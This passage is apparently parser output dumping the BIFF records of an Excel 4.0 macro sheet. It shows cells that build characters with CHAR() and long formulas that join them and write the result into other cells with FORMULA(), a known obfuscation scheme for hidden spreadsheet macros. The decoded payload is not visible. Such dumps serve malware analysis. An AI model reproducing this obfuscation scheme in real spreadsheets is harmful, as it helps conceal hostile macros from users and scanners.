                 0006     28 FORMULA : Cell Formula - R2C7 len=6 ptgInt 65 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R2C8 len=6 ptgInt 67 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R2C9 len=6 ptgInt 67 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006    276 FORMULA : Cell Formula - R2C10 len=254 ptgRefV R1C2 ptgRefV R2C2 ptgConcat ptgRefV R4C2 ptgConcat ptgRefV R5C2 ptgConcat ptgRefV R6C2 ptgConcat ptgRefV R7C2 ptgConcat ptgRefV R8C2 ptgConcat ptgRefV R9C2 ptgConcat ptgRefV R11C2 ptgConcat ptgRefV R12C2 ptgConcat ptgRefV R13C2 ptgConcat ptgRefV R14C2 ptgConcat ptgRefV R15C2 ptgConcat ptgRefV R16C2 ptgConcat ptgRefV R17C2 ptgConcat ptgRefV R18C2 ptgConcat ptgRefV R19C2 ptgConcat ptgRefV R21C2 ptgConcat ptgRefV R22C2 ptgConcat ptgRefV R23C2 ptgConcat ptgRefV R24C2 ptgConcat ptgRefV R25C2 ptgConcat ptgRefV R26C2 ptgConcat ptgRefV R28C2 ptgConcat ptgRefV R29C2 ptgConcat ptgRefV R30C2 ptgConcat ptgRefV R31C2 ptgConcat ptgRefV R32C2 ptgConcat ptgRefV R33C2 ptgConcat ptgRefV R34C2 ptgConcat ptgRefV R35C2 ptgConcat ptgRefV R36C2 ptgConcat ptgRefV R37C2 ptgConcat ptgRefV R38C2 ptgConcat ptgRefV R39C2 ptgConcat ptgRefV R40C2 ptgConcat ptgRefV R41C2 ptgConcat ptgRefV R42C2 ptgConcat ptgRefV R43C2 ptgConcat ptgRefV R44C2 ptgConcat ptgRefV R45C2 ptgConcat ptgRef R4C11 ptgFuncVarV args 2 func FORMULA (0x8060) 
                 0006     28 FORMULA : Cell Formula - R3C1 len=6 ptgInt 70 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R3C2 len=6 ptgInt 70 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R3C3 len=6 ptgInt 70 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R3C4 len=6 ptgInt 70 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R3C5 len=6 ptgInt 70 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R3C6 len=6 ptgInt 70 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R3C7 len=6 ptgInt 70 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R3C8 len=6 ptgInt 70 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R3C9 len=6 ptgInt 70 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R4C1 len=6 ptgInt 70 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R4C2 len=6 ptgInt 70 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R4C3 len=6 ptgInt 70 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R4C4 len=6 ptgInt 70 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R4C5 len=6 ptgInt 70 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R4C6 len=6 ptgInt 65 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R4C7 len=6 ptgInt 76 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R4C8 len=6 ptgInt 65 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R4C9 len=6 ptgInt 76 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006    240 FORMULA : Cell Formula - R4C10 len=218 ptgRefV R1C3 ptgRefV R2C3 ptgConcat ptgRefV R4C3 ptgConcat ptgRefV R5C3 ptgConcat ptgRefV R6C3 ptgConcat ptgRefV R7C3 ptgConcat ptgRefV R8C3 ptgConcat ptgRefV R9C3 ptgConcat ptgRefV R11C3 ptgConcat ptgRefV R12C3 ptgConcat ptgRefV R13C3 ptgConcat ptgRefV R14C3 ptgConcat ptgRefV R15C3 ptgConcat ptgRefV R16C3 ptgConcat ptgRefV R17C3 ptgConcat ptgRefV R18C3 ptgConcat ptgRefV R19C3 ptgConcat ptgRefV R21C3 ptgConcat ptgRefV R22C3 ptgConcat ptgRefV R23C3 ptgConcat ptgRefV R24C3 ptgConcat ptgRefV R25C3 ptgConcat ptgRefV R26C3 ptgConcat ptgRefV R28C3 ptgConcat ptgRefV R29C3 ptgConcat ptgRefV R30C3 ptgConcat ptgRefV R31C3 ptgConcat ptgRefV R32C3 ptgConcat ptgRefV R33C3 ptgConcat ptgRefV R34C3 ptgConcat ptgRefV R35C3 ptgConcat ptgRefV R36C3 ptgConcat ptgRefV R37C3 ptgConcat ptgRefV R38C3 ptgConcat ptgRefV R39C3 ptgConcat ptgRef R5C11 ptgFuncVarV args 2 func FORMULA (0x8060) 
                 0006     28 FORMULA : Cell Formula - R5C1 len=6 ptgInt 40 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R5C2 len=6 ptgInt 40 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R5C3 len=6 ptgInt 40 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R5C4 len=6 ptgInt 40 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R5C5 len=6 ptgInt 40 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R5C6 len=6 ptgInt 76 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R5C7 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R5C8 len=6 ptgInt 76 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R5C9 len=6 ptgInt 79 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006    240 FORMULA : Cell Formula - R5C10 len=218 ptgRefV R1C4 ptgRefV R2C4 ptgConcat ptgRefV R4C4 ptgConcat ptgRefV R5C4 ptgConcat ptgRefV R6C4 ptgConcat ptgRefV R7C4 ptgConcat ptgRefV R8C4 ptgConcat ptgRefV R9C4 ptgConcat ptgRefV R11C4 ptgConcat ptgRefV R12C4 ptgConcat ptgRefV R13C4 ptgConcat ptgRefV R14C4 ptgConcat ptgRefV R15C4 ptgConcat ptgRefV R16C4 ptgConcat ptgRefV R17C4 ptgConcat ptgRefV R18C4 ptgConcat ptgRefV R19C4 ptgConcat ptgRefV R21C4 ptgConcat ptgRefV R22C4 ptgConcat ptgRefV R23C4 ptgConcat ptgRefV R24C4 ptgConcat ptgRefV R25C4 ptgConcat ptgRefV R26C4 ptgConcat ptgRefV R28C4 ptgConcat ptgRefV R29C4 ptgConcat ptgRefV R30C4 ptgConcat ptgRefV R31C4 ptgConcat ptgRefV R32C4 ptgConcat ptgRefV R33C4 ptgConcat ptgRefV R34C4 ptgConcat ptgRefV R35C4 ptgConcat ptgRefV R36C4 ptgConcat ptgRefV R37C4 ptgConcat ptgRefV R38C4 ptgConcat ptgRefV R39C4 ptgConcat ptgRef R6C11 ptgFuncVarV args 2 func FORMULA (0x8060) 
                 0006     28 FORMULA : Cell Formula - R6C1 len=6 ptgInt 71 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R6C2 len=6 ptgInt 71 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R6C3 len=6 ptgInt 71 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R6C4 len=6 ptgInt 71 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R6C5 len=6 ptgInt 73 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R6C6 len=13 ptgInt 76 ptgFuncV CHAR (0x006f) ptgInt 40 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R6C7 len=6 ptgInt 82 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R6C8 len=6 ptgInt 76 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R6C9 len=6 ptgInt 83 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006    408 FORMULA : Cell Formula - R6C10 len=386 ptgRefV R1C5 ptgRefV R2C5 ptgConcat ptgRefV R4C5 ptgConcat ptgRefV R5C5 ptgConcat ptgRefV R6C5 ptgConcat ptgRefV R7C5 ptgConcat ptgRefV R8C5 ptgConcat ptgRefV R9C5 ptgConcat ptgRefV R11C5 ptgConcat ptgRefV R12C5 ptgConcat ptgRefV R13C5 ptgConcat ptgRefV R14C5 ptgConcat ptgRefV R15C5 ptgConcat ptgRefV R16C5 ptgConcat ptgRefV R17C5 ptgConcat ptgRefV R18C5 ptgConcat ptgRefV R19C5 ptgConcat ptgRefV R21C5 ptgConcat ptgRefV R22C5 ptgConcat ptgRefV R23C5 ptgConcat ptgRefV R24C5 ptgConcat ptgRefV R25C5 ptgConcat ptgRefV R26C5 ptgConcat ptgRefV R28C5 ptgConcat ptgRefV R29C5 ptgConcat ptgRefV R30C5 ptgConcat ptgRefV R31C5 ptgConcat ptgRefV R32C5 ptgConcat ptgRefV R33C5 ptgConcat ptgRefV R34C5 ptgConcat ptgRefV R35C5 ptgConcat ptgRefV R36C5 ptgConcat ptgRefV R37C5 ptgConcat ptgRefV R38C5 ptgConcat ptgRefV R39C5 ptgConcat ptgRefV R40C5 ptgConcat ptgRefV R41C5 ptgConcat ptgRefV R42C5 ptgConcat ptgRefV R43C5 ptgConcat ptgRefV R44C5 ptgConcat ptgRefV R45C5 ptgConcat ptgRefV R46C5 ptgConcat ptgRefV R48C5 ptgConcat ptgRefV R49C5 ptgConcat ptgRefV R50C5 ptgConcat ptgRefV R52C5 ptgConcat ptgRefV R53C5 ptgConcat ptgRefV R54C5 ptgConcat ptgRefV R55C5 ptgConcat ptgRefV R56C5 ptgConcat ptgRefV R57C5 ptgConcat ptgRefV R59C5 ptgConcat ptgRefV R60C5 ptgConcat ptgRefV R61C5 ptgConcat ptgRefV R62C5 ptgConcat ptgRefV R63C5 ptgConcat ptgRefV R64C5 ptgConcat ptgRefV R65C5 ptgConcat ptgRefV R66C5 ptgConcat ptgRefV R67C5 ptgConcat ptgRefV R68C5 ptgConcat ptgRefV R69C5 ptgConcat ptgRefV R70C5 ptgConcat ptgRef R7C11 ptgFuncVarV args 2 func FORMULA (0x8060) 
                 0006     28 FORMULA : Cell Formula - R7C1 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R7C2 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R7C3 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R7C4 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R7C5 len=6 ptgInt 83 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R7C6 len=6 ptgInt 34 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R7C7 len=6 ptgInt 84 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R7C8 len=13 ptgInt 40 ptgFuncV CHAR (0x006f) ptgInt 34 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R7C9 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006    726 FORMULA : Cell Formula - R7C10 len=704 ptgRefV R1C6 ptgRefV R2C6 ptgConcat ptgRefV R4C6 ptgConcat ptgRefV R5C6 ptgConcat ptgRefV R6C6 ptgConcat ptgRefV R7C6 ptgConcat ptgRefV R8C6 ptgConcat ptgRefV R9C6 ptgConcat ptgRefV R11C6 ptgConcat ptgRefV R12C6 ptgConcat ptgRefV R13C6 ptgConcat ptgRefV R14C6 ptgConcat ptgRefV R15C6 ptgConcat ptgRefV R16C6 ptgConcat ptgRefV R17C6 ptgConcat ptgRefV R18C6 ptgConcat ptgRefV R19C6 ptgConcat ptgRefV R21C6 ptgConcat ptgRefV R22C6 ptgConcat ptgRefV R23C6 ptgConcat ptgRefV R24C6 ptgConcat ptgRefV R25C6 ptgConcat ptgRefV R26C6 ptgConcat ptgRefV R28C6 ptgConcat ptgRefV R29C6 ptgConcat ptgRefV R30C6 ptgConcat ptgRefV R31C6 ptgConcat ptgRefV R32C6 ptgConcat ptgRefV R33C6 ptgConcat ptgRefV R34C6 ptgConcat ptgRefV R35C6 ptgConcat ptgRefV R36C6 ptgConcat ptgRefV R37C6 ptgConcat ptgRefV R38C6 ptgConcat ptgRefV R39C6 ptgConcat ptgRefV R40C6 ptgConcat ptgRefV R41C6 ptgConcat ptgRefV R42C6 ptgConcat ptgRefV R43C6 ptgConcat ptgRefV R44C6 ptgConcat ptgRefV R45C6 ptgConcat ptgRefV R46C6 ptgConcat ptgRefV R48C6 ptgConcat ptgRefV R49C6 ptgConcat ptgRefV R50C6 ptgConcat ptgRefV R52C6 ptgConcat ptgRefV R53C6 ptgConcat ptgRefV R54C6 ptgConcat ptgRefV R55C6 ptgConcat ptgRefV R56C6 ptgConcat ptgRefV R57C6 ptgConcat ptgRefV R59C6 ptgConcat ptgRefV R60C6 ptgConcat ptgRefV R61C6 ptgConcat ptgRefV R62C6 ptgConcat ptgRefV R63C6 ptgConcat ptgRefV R64C6 ptgConcat ptgRefV R65C6 ptgConcat ptgRefV R66C6 ptgConcat ptgRefV R67C6 ptgConcat ptgRefV R68C6 ptgConcat ptgRefV R69C6 ptgConcat ptgRefV R70C6 ptgConcat ptgRefV R71C6 ptgConcat ptgRefV R72C6 ptgConcat ptgRefV R73C6 ptgConcat ptgRefV R74C6 ptgConcat ptgRefV R75C6 ptgConcat ptgRefV R76C6 ptgConcat ptgRefV R77C6 ptgConcat ptgRefV R78C6 ptgConcat ptgRefV R79C6 ptgConcat ptgRefV R80C6 ptgConcat ptgRefV R81C6 ptgConcat ptgRefV R82C6 ptgConcat ptgRefV R83C6 ptgConcat ptgRefV R84C6 ptgConcat ptgRefV R85C6 ptgConcat ptgRefV R86C6 ptgConcat ptgRefV R87C6 ptgConcat ptgRefV R88C6 ptgConcat ptgRefV R89C6 ptgConcat ptgRefV R90C6 ptgConcat ptgRefV R91C6 ptgConcat ptgRefV R92C6 ptgConcat ptgRefV R93C6 ptgConcat ptgRefV R94C6 ptgConcat ptgRefV R95C6 ptgConcat ptgRefV R96C6 ptgConcat ptgRefV R97C6 ptgConcat ptgRefV R98C6 ptgConcat ptgRefV R99C6 ptgConcat ptgRefV R100C6 ptgConcat ptgRefV R101C6 ptgConcat ptgRefV R102C6 ptgConcat ptgRefV R103C6 ptgConcat ptgRefV R104C6 ptgConcat ptgRefV R105C6 ptgConcat ptgRefV R106C6 ptgConcat ptgRefV R107C6 ptgConcat ptgRefV R108C6 ptgConcat ptgRefV R109C6 ptgConcat ptgRefV R110C6 ptgConcat ptgRefV R111C6 ptgConcat ptgRefV R112C6 ptgConcat ptgRefV R113C6 ptgConcat ptgRefV R114C6 ptgConcat ptgRefV R115C6 ptgConcat ptgRefV R116C6 ptgConcat ptgRefV R117C6 ptgConcat ptgRefV R118C6 ptgConcat ptgRefV R119C6 ptgConcat ptgRefV R120C6 ptgConcat ptgRefV R121C6 ptgConcat ptgRefV R122C6 ptgConcat ptgRefV R123C6 ptgConcat ptgRef R8C11 ptgFuncVarV args 2 func FORMULA (0x8060) 
                 0006     28 FORMULA : Cell Formula - R8C1 len=6 ptgInt 84 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R8C2 len=6 ptgInt 84 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R8C3 len=6 ptgInt 84 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R8C4 len=6 ptgInt 84 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R8C5 len=6 ptgInt 78 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R8C6 len=6 ptgInt 117 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R8C7 len=6 ptgInt 40 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R8C8 len=6 ptgInt 83 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R8C9 len=6 ptgInt 40 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006    594 FORMULA : Cell Formula - R8C10 len=572 ptgRefV R1C7 ptgRefV R2C7 ptgConcat ptgRefV R4C7 ptgConcat ptgRefV R5C7 ptgConcat ptgRefV R6C7 ptgConcat ptgRefV R7C7 ptgConcat ptgRefV R8C7 ptgConcat ptgRefV R9C7 ptgConcat ptgRefV R11C7 ptgConcat ptgRefV R12C7 ptgConcat ptgRefV R13C7 ptgConcat ptgRefV R14C7 ptgConcat ptgRefV R15C7 ptgConcat ptgRefV R16C7 ptgConcat ptgRefV R17C7 ptgConcat ptgRefV R18C7 ptgConcat ptgRefV R19C7 ptgConcat ptgRefV R21C7 ptgConcat ptgRefV R22C7 ptgConcat ptgRefV R23C7 ptgConcat ptgRefV R24C7 ptgConcat ptgRefV R25C7 ptgConcat ptgRefV R26C7 ptgConcat ptgRefV R28C7 ptgConcat ptgRefV R29C7 ptgConcat ptgRefV R30C7 ptgConcat ptgRefV R31C7 ptgConcat ptgRefV R32C7 ptgConcat ptgRefV R33C7 ptgConcat ptgRefV R34C7 ptgConcat ptgRefV R35C7 ptgConcat ptgRefV R36C7 ptgConcat ptgRefV R37C7 ptgConcat ptgRefV R38C7 ptgConcat ptgRefV R39C7 ptgConcat ptgRefV R40C7 ptgConcat ptgRefV R41C7 ptgConcat ptgRefV R42C7 ptgConcat ptgRefV R43C7 ptgConcat ptgRefV R44C7 ptgConcat ptgRefV R45C7 ptgConcat ptgRefV R46C7 ptgConcat ptgRefV R48C7 ptgConcat ptgRefV R49C7 ptgConcat ptgRefV R50C7 ptgConcat ptgRefV R52C7 ptgConcat ptgRefV R53C7 ptgConcat ptgRefV R54C7 ptgConcat ptgRefV R55C7 ptgConcat ptgRefV R56C7 ptgConcat ptgRefV R57C7 ptgConcat ptgRefV R59C7 ptgConcat ptgRefV R60C7 ptgConcat ptgRefV R61C7 ptgConcat ptgRefV R62C7 ptgConcat ptgRefV R63C7 ptgConcat ptgRefV R64C7 ptgConcat ptgRefV R65C7 ptgConcat ptgRefV R66C7 ptgConcat ptgRefV R67C7 ptgConcat ptgRefV R68C7 ptgConcat ptgRefV R69C7 ptgConcat ptgRefV R70C7 ptgConcat ptgRefV R71C7 ptgConcat ptgRefV R72C7 ptgConcat ptgRefV R73C7 ptgConcat ptgRefV R74C7 ptgConcat ptgRefV R75C7 ptgConcat ptgRefV R76C7 ptgConcat ptgRefV R77C7 ptgConcat ptgRefV R78C7 ptgConcat ptgRefV R79C7 ptgConcat ptgRefV R80C7 ptgConcat ptgRefV R81C7 ptgConcat ptgRefV R82C7 ptgConcat ptgRefV R83C7 ptgConcat ptgRefV R84C7 ptgConcat ptgRefV R85C7 ptgConcat ptgRefV R86C7 ptgConcat ptgRefV R87C7 ptgConcat ptgRefV R88C7 ptgConcat ptgRefV R89C7 ptgConcat ptgRefV R90C7 ptgConcat ptgRefV R91C7 ptgConcat ptgRefV R92C7 ptgConcat ptgRefV R93C7 ptgConcat ptgRefV R94C7 ptgConcat ptgRefV R95C7 ptgConcat ptgRefV R96C7 ptgConcat ptgRefV R97C7 ptgConcat ptgRefV R98C7 ptgConcat ptgRefV R99C7 ptgConcat ptgRefV R100C7 ptgConcat ptgRefV R101C7 ptgConcat ptgRef R9C11 ptgFuncVarV args 2 func FORMULA (0x8060) 
                 0006     28 FORMULA : Cell Formula - R9C1 len=6 ptgInt 46 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R9C2 len=6 ptgInt 46 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R9C3 len=6 ptgInt 46 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R9C4 len=6 ptgInt 46 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R9C5 len=6 ptgInt 85 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R9C6 len=6 ptgInt 114 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R9C7 len=6 ptgInt 34 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R9C8 len=6 ptgInt 104 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R9C9 len=6 ptgInt 70 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006    864 FORMULA : Cell Formula - R9C10 len=842 ptgRefV R1C8 ptgRefV R2C8 ptgConcat ptgRefV R4C8 ptgConcat ptgRefV R5C8 ptgConcat ptgRefV R6C8 ptgConcat ptgRefV R7C8 ptgConcat ptgRefV R8C8 ptgConcat ptgRefV R9C8 ptgConcat ptgRefV R11C8 ptgConcat ptgRefV R12C8 ptgConcat ptgRefV R13C8 ptgConcat ptgRefV R14C8 ptgConcat ptgRefV R15C8 ptgConcat ptgRefV R16C8 ptgConcat ptgRefV R17C8 ptgConcat ptgRefV R18C8 ptgConcat ptgRefV R19C8 ptgConcat ptgRefV R21C8 ptgConcat ptgRefV R22C8 ptgConcat ptgRefV R23C8 ptgConcat ptgRefV R24C8 ptgConcat ptgRefV R25C8 ptgConcat ptgRefV R26C8 ptgConcat ptgRefV R28C8 ptgConcat ptgRefV R29C8 ptgConcat ptgRefV R30C8 ptgConcat ptgRefV R31C8 ptgConcat ptgRefV R32C8 ptgConcat ptgRefV R33C8 ptgConcat ptgRefV R34C8 ptgConcat ptgRefV R35C8 ptgConcat ptgRefV R36C8 ptgConcat ptgRefV R37C8 ptgConcat ptgRefV R38C8 ptgConcat ptgRefV R39C8 ptgConcat ptgRefV R40C8 ptgConcat ptgRefV R41C8 ptgConcat ptgRefV R42C8 ptgConcat ptgRefV R43C8 ptgConcat ptgRefV R44C8 ptgConcat ptgRefV R45C8 ptgConcat ptgRefV R46C8 ptgConcat ptgRefV R48C8 ptgConcat ptgRefV R49C8 ptgConcat ptgRefV R50C8 ptgConcat ptgRefV R52C8 ptgConcat ptgRefV R53C8 ptgConcat ptgRefV R54C8 ptgConcat ptgRefV R55C8 ptgConcat ptgRefV R56C8 ptgConcat ptgRefV R57C8 ptgConcat ptgRefV R59C8 ptgConcat ptgRefV R60C8 ptgConcat ptgRefV R61C8 ptgConcat ptgRefV R62C8 ptgConcat ptgRefV R63C8 ptgConcat ptgRefV R64C8 ptgConcat ptgRefV R65C8 ptgConcat ptgRefV R66C8 ptgConcat ptgRefV R67C8 ptgConcat ptgRefV R68C8 ptgConcat ptgRefV R69C8 ptgConcat ptgRefV R70C8 ptgConcat ptgRefV R71C8 ptgConcat ptgRefV R72C8 ptgConcat ptgRefV R73C8 ptgConcat ptgRefV R74C8 ptgConcat ptgRefV R75C8 ptgConcat ptgRefV R76C8 ptgConcat ptgRefV R77C8 ptgConcat ptgRefV R78C8 ptgConcat ptgRefV R79C8 ptgConcat ptgRefV R80C8 ptgConcat ptgRefV R81C8 ptgConcat ptgRefV R82C8 ptgConcat ptgRefV R83C8 ptgConcat ptgRefV R84C8 ptgConcat ptgRefV R85C8 ptgConcat ptgRefV R86C8 ptgConcat ptgRefV R87C8 ptgConcat ptgRefV R88C8 ptgConcat ptgRefV R89C8 ptgConcat ptgRefV R90C8 ptgConcat ptgRefV R91C8 ptgConcat ptgRefV R92C8 ptgConcat ptgRefV R93C8 ptgConcat ptgRefV R94C8 ptgConcat ptgRefV R95C8 ptgConcat ptgRefV R96C8 ptgConcat ptgRefV R97C8 ptgConcat ptgRefV R98C8 ptgConcat ptgRefV R99C8 ptgConcat ptgRefV R100C8 ptgConcat ptgRefV R101C8 ptgConcat ptgRefV R102C8 ptgConcat ptgRefV R103C8 ptgConcat ptgRefV R104C8 ptgConcat ptgRefV R105C8 ptgConcat ptgRefV R106C8 ptgConcat ptgRefV R107C8 ptgConcat ptgRefV R108C8 ptgConcat ptgRefV R109C8 ptgConcat ptgRefV R110C8 ptgConcat ptgRefV R111C8 ptgConcat ptgRefV R112C8 ptgConcat ptgRefV R113C8 ptgConcat ptgRefV R114C8 ptgConcat ptgRefV R115C8 ptgConcat ptgRefV R116C8 ptgConcat ptgRefV R117C8 ptgConcat ptgRefV R118C8 ptgConcat ptgRefV R119C8 ptgConcat ptgRefV R120C8 ptgConcat ptgRefV R121C8 ptgConcat ptgRefV R122C8 ptgConcat ptgRefV R123C8 ptgConcat ptgRefV R124C8 ptgConcat ptgRefV R125C8 ptgConcat ptgRefV R126C8 ptgConcat ptgRefV R127C8 ptgConcat ptgRefV R128C8 ptgConcat ptgRefV R129C8 ptgConcat ptgRefV R130C8 ptgConcat ptgRefV R131C8 ptgConcat ptgRefV R132C8 ptgConcat ptgRefV R133C8 ptgConcat ptgRefV R134C8 ptgConcat ptgRefV R135C8 ptgConcat ptgRefV R136C8 ptgConcat ptgRefV R137C8 ptgConcat ptgRefV R138C8 ptgConcat ptgRefV R139C8 ptgConcat ptgRefV R140C8 ptgConcat ptgRefV R141C8 ptgConcat ptgRefV R142C8 ptgConcat ptgRefV R143C8 ptgConcat ptgRefV R144C8 ptgConcat ptgRefV R145C8 ptgConcat ptgRefV R146C8 ptgConcat ptgRef R11C11 ptgFuncVarV args 2 func FORMULA (0x8060) 
                 0006     28 FORMULA : Cell Formula - R10C1 len=6 ptgInt 71 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R10C2 len=5 ptgExp R10C2 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R10C3 len=5 ptgExp R10C2 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R10C4 len=5 ptgExp R10C2 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R10C5 len=5 ptgExp R10C2 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R10C6 len=5 ptgExp R10C2 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R10C7 len=5 ptgExp R10C2 
                 0207      4 STRING : String Value of a Formula - 
